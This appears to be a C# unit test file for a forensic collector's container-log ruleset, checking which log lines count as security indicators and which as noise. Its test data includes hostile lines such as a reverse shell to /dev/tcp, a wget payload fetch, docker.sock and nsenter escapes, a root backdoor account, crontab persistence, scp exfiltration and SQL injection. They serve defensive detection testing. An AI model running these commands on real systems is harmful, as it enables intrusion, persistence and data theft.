using ForenSight.Modules.Linux;
using Xunit;

namespace ForenSight.Tests.Functional;

/// <summary>
/// The enumerated security-indicator ruleset that decides what a container's stdout/stderr
/// contributes (Gateway #21 amendment, operator decision 2026-09-02, which formally supersedes §7
/// Q1's "Lab = full logs").
///
/// Every "collected" line here is one an investigation reads. Every "dropped" line is application
/// output that evidences nothing. The two ordering tests are the ones that matter most: a line that
/// LOOKS like liveness chatter but carries an indicator must survive, and the cap must bite at the
/// oldest end.
/// </summary>
public sealed class ContainerLogRulesTests
{
    private static string? RuleFor(string message)
    {
        var outcome = ContainerLogRules.Classify(message, out var rule);
        return outcome == ContainerLogRules.Outcome.Kept ? rule : null;
    }

    [Theory]
    // credential material printed into the log — the line is both finding and exposure
    [InlineData("-----BEGIN OPENSSH PRIVATE KEY-----", "secret-exposure")]
    [InlineData("env: AWS_KEY=AKIAIOSFODNN7EXAMPLE", "secret-exposure")]
    [InlineData("DB_PASSWORD=hunter2 loaded from env", "secret-exposure")]
    // Missed on a real host by a rule anchored as \bsecret\b: '_' is a word character, so there is no
    // boundary inside AWS_SECRET_ACCESS_KEY. Real credential variables carry the keyword in the middle.
    [InlineData("AWS_SECRET_ACCESS_KEY=wJalrXUtnFEMI/K7MDENG loaded", "secret-exposure")]
    [InlineData("GITHUB_ACCESS_TOKEN_2: ghp_abcdefghijklmnopqrst", "secret-exposure")]
    [InlineData("Authorization: Bearer eyJhbGciOi", "secret-exposure")]
    // authentication / authorization refusal
    [InlineData("pam_unix(sshd:auth): authentication failure; rhost=10.0.0.9", "auth-failure")]
    [InlineData("Failed password for invalid user admin from 203.0.113.9", "auth-failure")]
    [InlineData("10.0.0.5 - - [01/Sep/2026] \"GET /api/keys HTTP/1.1\" 403 12", "auth-failure")]
    [InlineData("upstream returned status=401 for /v1/token", "auth-failure")]
    // privilege escalation
    [InlineData("sudo: appuser : TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/bin/sh", "privilege-escalation")]
    [InlineData("useradd -o -u 0 -g 0 backdoor", "privilege-escalation")]
    [InlineData("container started with --privileged", "privilege-escalation")]
    // container escape primitives
    [InlineData("curl --unix-socket /var/run/docker.sock http://localhost/containers/json", "container-escape")]
    [InlineData("writing to cgroup release_agent", "container-escape")]
    [InlineData("nsenter -t 1 -m -u -i -n -p", "container-escape")]
    // shell / interpreter / remote payload
    [InlineData("sh -c 'wget http://198.51.100.7/x -O /tmp/x'", "shell-execution")]
    [InlineData("bash -i >& /dev/tcp/198.51.100.7/4444 0>&1", "shell-execution")]
    [InlineData("python3 -c 'import socket,os,pty'", "shell-execution")]
    // web attack surface
    [InlineData("172.17.0.1 - - [01/Sep/2026] \"POST /admin/upload.php\" 200 31", "web-attack")]
    [InlineData("GET /.env HTTP/1.1", "web-attack")]
    [InlineData("query: id=1 UNION SELECT username,password FROM users", "web-attack")]
    [InlineData("GET /index.php?page=../../../var/www/config.inc", "web-attack")]
    // Two rules legitimately match this one; the FIRST in the table names it, by documented design,
    // and /etc/passwd is the more specific signal than the traversal that reached it.
    [InlineData("GET /index.php?page=../../etc/passwd", "privilege-escalation")]
    // persistence
    [InlineData("appending key to /root/.ssh/authorized_keys", "persistence")]
    [InlineData("crontab -l | { cat; echo '* * * * * /tmp/x'; } | crontab -", "persistence")]
    // exfiltration channels
    [InlineData("uploading dump to https://transfer.sh/abc", "exfiltration")]
    [InlineData("scp /data/db.sql user@198.51.100.7:/tmp", "exfiltration")]
    // the broad sweep the operator asked for by name — and it is LAST, so it never steals a label
    [InlineData("ERROR: connection refused", "error-fault")]
    [InlineData("OOMKilled: container exceeded memory limit", "error-fault")]
    public void A_security_indicator_line_is_collected_and_names_its_rule(string message, string expectedRule) =>
        Assert.Equal(expectedRule, RuleFor(message));

    [Theory]
    // Liveness tokens on a timer. Measured on the project's Ubuntu VM: 1,411 consecutive "heartbeat".
    [InlineData("heartbeat")]
    [InlineData("ping")]
    [InlineData("ok")]
    [InlineData("healthcheck: ok")]
    [InlineData("readiness probe passed")]
    [InlineData("GET /healthz HTTP/1.1 200 2")]
    // Bare "<name>-<counter> <filler>" generator output — no timestamp, no level, no punctuation.
    // Observed as this project's own load-test fixture, 20,001 lines of it.
    [InlineData("LOGLINE-19999 padding-padding-padding-padding")]
    [InlineData("SEQ-42")]
    [InlineData("")]
    [InlineData("   ")]
    public void Operational_chatter_is_not_collected(string message) =>
        Assert.Null(RuleFor(message));

    [Theory]
    // Ordinary application output. Nothing here evidences an actor's action, so none of it is a fact.
    [InlineData("Listening on port 8080")]
    [InlineData("Loaded 42 records from cache")]
    // A bare three-digit number is not an HTTP status. Found by probing the ruleset against 200,000
    // synthetic lines: "LOGLINE-401" was being reported as an authentication failure.
    [InlineData("LOGLINE-401 padding-padding")]
    [InlineData("processed 403 records")]
    [InlineData("172.17.0.1 - - [01/Sep/2026] \"GET /index.html\" 200 5120")]
    public void Ordinary_application_output_is_not_collected(string message) =>
        Assert.Null(RuleFor(message));

    /// <summary>Indicators are evaluated BEFORE the noise patterns on purpose. A substring noise rule
    /// that ran first would eat this line, and a failing health probe is a real finding.</summary>
    [Theory]
    [InlineData("healthcheck failed")]
    [InlineData("liveness probe error: connection refused")]
    public void A_noise_shaped_line_carrying_an_indicator_survives(string message) =>
        Assert.NotNull(RuleFor(message));

    /// <summary>Word-bounded, so the broad sweep does not fire on a substring inside another word.</summary>
    [Theory]
    [InlineData("terrorism report generated")]
    [InlineData("unfailingly consistent output")]
    public void The_broad_fault_sweep_is_word_bounded(string message) =>
        Assert.Null(RuleFor(message));

    [Fact]
    public void Rules_run_over_the_whole_file_and_the_cap_drops_the_oldest_matches()
    {
        // A match far back in the file must still be found — the cap applies to what MATCHED, not to
        // a raw tail, which is the whole point of scanning first and capping second.
        var lines = new List<string> { "sudo: the oldest match of all" };
        for (var i = 0; i < 200_000; i++)
            lines.Add($"LOGLINE-{i} padding-padding");
        for (var i = 0; i < ContainerLogRules.DefaultMaxLinesPerContainer; i++)
            lines.Add($"ERROR: fault number {i}");

        var tally = new ContainerLogRules.Tally();
        var kept = ContainerLogRules.Apply(lines, m => m, rulesApplied: true, tally);

        Assert.Equal(ContainerLogRules.DefaultMaxLinesPerContainer, kept.Count);
        Assert.Equal(1, tally.CappedOut);
        Assert.DoesNotContain(kept, k => k.Raw.StartsWith("sudo:", StringComparison.Ordinal)); // oldest dropped
        Assert.Equal($"ERROR: fault number {ContainerLogRules.DefaultMaxLinesPerContainer - 1}", kept[^1].Raw);
        Assert.Equal(200_000, tally.NoiseDropped);
    }

    [Fact]
    public void The_opt_out_collects_every_line_uncapped_and_labels_none()
    {
        var lines = Enumerable.Range(0, ContainerLogRules.DefaultMaxLinesPerContainer + 10)
            .Select(i => $"heartbeat {i}").ToList();

        var tally = new ContainerLogRules.Tally();
        var kept = ContainerLogRules.Apply(lines, m => m, rulesApplied: false, tally);

        Assert.Equal(lines.Count, kept.Count);
        Assert.Equal(0, tally.CappedOut);
        Assert.All(kept, k => Assert.Null(k.MatchedRule));
    }

    /// <summary>The amendment's metadata requirement: the original file's shape and exactly what the
    /// rules did to it, so the full log can be retrieved from the target by hand.</summary>
    [Fact]
    public void The_summary_fact_records_the_original_file_shape_and_what_was_dropped()
    {
        var tally = new ContainerLogRules.Tally();
        ContainerLogRules.Apply(
            new[] { "sudo: root shell", "heartbeat", "just some output" }, m => m, rulesApplied: true, tally);

        var fact = ContainerLogRules.BuildSummaryFact(
            "linux.containers.lab", "docker", "abc123",
            "/var/lib/docker/containers/abc123/abc123-json.log",
            fileBytes: 2_307_104, totalLines: 20_001, readTruncated: true, tally, rulesApplied: true);

        Assert.Equal(ContainerLogRules.SummarySub, fact.SubArtifact);
        Assert.Equal("/var/lib/docker/containers/abc123/abc123-json.log", fact.Fields["source_file"]);
        Assert.Equal("20001", fact.Fields["total_lines"]);
        Assert.Equal("2307104", fact.Fields["size_bytes"]);
        Assert.Equal("true", fact.Fields["truncated"]);
        Assert.Equal("true", fact.Fields["read_truncated"]);
        Assert.Equal("1", fact.Fields["lines_collected"]);
        Assert.Equal("1", fact.Fields["dropped_operational_noise"]);
        Assert.Equal("1", fact.Fields["dropped_no_indicator"]);
        Assert.Equal("privilege-escalation=1", fact.Fields["matched_rules"]);
        Assert.Equal("5000", fact.Fields["max_lines_per_container"]);
        Assert.Null(fact.Severity); // a collector never scores
    }

    [Fact]
    public void An_untruncated_unfiltered_log_says_so()
    {
        var tally = new ContainerLogRules.Tally();
        ContainerLogRules.Apply(new[] { "sudo: root shell" }, m => m, rulesApplied: true, tally);

        var fact = ContainerLogRules.BuildSummaryFact(
            "linux.containers", "podman", "def456", "/x/ctr.log",
            fileBytes: 18, totalLines: 1, readTruncated: false, tally, rulesApplied: true);

        Assert.Equal("false", fact.Fields["truncated"]);
    }

    /// <summary>The ruleset has to be stateable in the exhibit, not just readable in the source.</summary>
    [Fact]
    public void Every_rule_is_named_and_carries_a_rationale()
    {
        var rules = ContainerLogRules.Describe().ToList();
        Assert.Equal(9, rules.Count);
        Assert.All(rules, r =>
        {
            Assert.False(string.IsNullOrWhiteSpace(r.Name));
            Assert.False(string.IsNullOrWhiteSpace(r.Rationale));
        });
        Assert.Equal("error-fault", rules[^1].Name); // the broad sweep must stay last
    }
}
